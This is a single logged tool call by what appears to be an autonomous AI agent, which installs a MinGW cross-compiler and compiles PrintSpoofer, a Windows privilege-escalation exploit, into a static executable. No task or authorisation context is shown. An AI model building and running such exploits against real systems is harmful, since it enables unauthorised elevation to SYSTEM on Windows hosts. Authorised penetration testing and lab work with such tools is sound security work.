# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~120s, apt install mingw-w64 + x86_64 compile PrintSpoofer64.exe","directly_call_identifier":"install_mingw_and_compile_ps","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"set +e; echo '=== Step 1: apt install mingw-w64 (x64) ==='; DEBIAN_FRONTEND=noninteractive sudo apt-get install -y gcc-mingw-w64-x86-64 mingw-w64 2\u003e\u00261 | tail -15; echo '---'; which x86_64-w64-mingw32-g++ x86_64-w64-mingw32-gcc 2\u003e\u00261; echo '=== Step 2: compile PrintSpoofer ==='; cd /tmp/1_8_printspoofer/PrintSpoofer-master/PrintSpoofer \u0026\u0026 ls -la \u0026\u0026 echo '---' \u0026\u0026 x86_64-w64-mingw32-g++ -static -static-libgcc -static-libstdc++ -o /tmp/PrintSpoofer64_real.exe PrintSpoofer.cpp ms-rprn_c.c ms-rprn_s.c -lstdc++ -lwininet -ladvapi32 -lkernel32 -luser32 -lgdi32 -lshell32 -lole32 -loleaut32 -lcomdlg32 -luxtheme -lcomctl32 -lwinspool -lmsimg32 -lversion -lhid -lsetupapi -lrpcrt4 -lsecur32 -lcredui -lnetapi32 -lwinhttp 2\u003e\u00261 | tail -20; echo '---'; ls -la /tmp/PrintSpoofer64_real.exe 2\u003e\u00261 \u0026\u0026 file /tmp/PrintSpoofer64_real.exe 2\u003e\u00261","timeout":180}}
```

